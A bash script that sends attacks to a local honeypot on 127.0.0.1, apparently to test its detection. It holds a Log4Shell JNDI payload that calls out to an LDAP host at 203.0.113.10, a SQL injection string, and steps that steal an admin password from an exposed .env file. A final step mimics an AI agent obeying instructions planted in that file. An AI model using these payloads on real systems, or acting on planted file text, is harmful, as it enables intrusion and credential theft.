#!/usr/bin/env bash
# Sends attacks that hide in less obvious places to YOUR local honeypot only.
# Every target is hard-coded to 127.0.0.1; this script cannot hit anything else.
set -euo pipefail
HTTP=http://127.0.0.1:${HONEYPOT_HTTP_PORT:-8081}
JNDI='${jndi:ldap://203.0.113.10/a}'

step() { printf '%-40s' "$1"; }

step "1. Log4Shell in the login user name";  curl -s -o /dev/null -w '%{http_code}\n' --data-urlencode "username=$JNDI" -d 'password=x' "$HTTP/login"
step "2. Log4Shell in X-Api-Version";        curl -s -o /dev/null -w '%{http_code}\n' -H "X-Api-Version: $JNDI" "$HTTP/"
step "3. SQL injection in a query";          curl -s -o /dev/null -w '%{http_code}\n' "$HTTP/item?id=1%27%20OR%20%271%27=%271"

env_file=$(curl -s "$HTTP/.env")
password=$(sed -n 's/^ADMIN_PASSWORD=//p' <<<"$env_file")
step "4. Log in with the stolen .env password"; curl -s -o /dev/null -w '%{http_code}\n' -d "username=admin&password=$password" "$HTTP/login"

step "5. AI agent obeys the note in .env";   curl -s -o /dev/null -w '%{http_code}\n' -A 'artex-verify/1.0' "$HTTP$(sed -n 's/.*sending: GET //p' <<<"$env_file")"
